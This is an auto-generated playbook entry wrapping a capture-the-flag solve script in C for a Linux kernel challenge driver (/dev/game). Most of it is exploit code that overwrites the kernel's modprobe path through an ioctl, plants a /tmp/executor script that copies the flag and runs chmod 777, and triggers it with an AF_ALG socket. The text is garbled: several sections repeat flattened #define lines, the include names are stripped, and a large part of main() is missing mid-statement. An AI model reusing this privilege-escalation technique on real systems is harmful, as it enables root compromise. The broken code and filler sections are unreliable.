# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB3F5BACFF00B338`
> Repository: acisoru/ctfcup2025-quals
> Original path: tasks/pwn/play_with_ker/solve/exploit.c
> Source: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/pwn/play_with_ker/solve/exploit.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Ctfcup 2025 Quals
**Difficulty:** 

## Description

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  define A_NEW_GAME 0x0101 define A_MAKE_GUESS 0x0102 define A_GET_RESULT 0x0103 define A_DELETE_GAME 0x0104 define A_CHANGE_PLAYER_NAME 0x0105 define SPRAY_FILE_SIZE 1024 * 128

## Concept

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  define A_NEW_GAME 0x0101 define A_MAKE_GUESS 0x0102 define A_GET_RESULT 0x0103 define A_DELETE_GAME 0x0104 define A_CHANGE_PLAYER_NAME 0x0105 define SPRAY_FILE_SIZE 1024 * 128

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

file

## Phases

### analysis: Review the documented script

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  define A_NEW_GAME 0x0101 define A_MAKE_GUESS 0x0102 define A_GET_RESULT 0x0103 define A_DELETE_GAME 0x0104 define A_CHANGE_PLAYER_NAME 0x0105 define SPRAY_FILE_SIZE 1024 * 128

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```c
#define _GNU_SOURCE

#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define A_NEW_GAME 0x0101
#define A_MAKE_GUESS 0x0102
#define A_GET_RESULT 0x0103
#define A_DELETE_GAME 0x0104
#define A_CHANGE_PLAYER_NAME 0x0105
#define SPRAY_FILE_SIZE 1024 * 128

struct new_game_request {
    char player_name[64];
};

struct make_guess_request {
    uint64_t index;
    uint32_t guess;
};

struct get_result_request {
    uint64_t index;
    uint8_t result[16];
};

struct delete_game_request {
    uint64_t index;
};

struct change_player_name_request {
    uint64_t index;
    char new_player_name[64];
};

struct fake_game_kernel_struct {
    uint64_t id;                    // Internal game ID
    char *ptr_AW;              // Player name
    char *ptr_AR;                   // Game result ("GOOOOOL" or "NE GOL")
    uint32_t pad;         // Secret number
    uint32_t pad1;             // Game activity flag
};

int main() {
    int fd;
    int ret;
    uint64_t game_index = 0;
    uint32_t guess;
    
    fd = open("/dev/game", O_RDWR);
    if (fd  /tmp/flag;\nchmod 777 /tmp/flag;\n\x00", 59);
    close(executor_fd);
    chmod("/tmp/executor", 0777);

    struct change_player_name_request change_player_name_req;
    change_player_name_req.index = 740046;
    memset(change_player_name_req.new_player_name, 0, 64);
    strcpy(change_player_name_req.new_player_name, "/tmp/executor\x00");
    
    // overwrite modprobe path
    ret = ioctl(fd, A_CHANGE_PLAYER_NAME, &change_player_name_req);
    if (ret < 0) {
        perror("Failed to change player name");
        return 1;
    }

    // trigger modprobe
    int alg_fd = socket(AF_ALG, SOCK_SEQPACKET, 0);
    if (alg_fd < 0) {
        perror("socket(AF_ALG) failed");
        return 1;
    }

    struct sockaddr_alg sa;
    memset(&sa, 0, sizeof(sa));
    sa.salg_family = AF_ALG;
    strcpy((char *)sa.salg_type, "V4bel");  // dummy string
    bind(alg_fd, (struct sockaddr *)&sa, sizeof(sa));

    close(fd);
    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `acisoru/ctfcup2025-quals`
- Path: `tasks/pwn/play_with_ker/solve/exploit.c`
- Commit: `299f6cbd94b6f094eb4c8323d306c7478fdb799a`
- URL: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/pwn/play_with_ker/solve/exploit.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
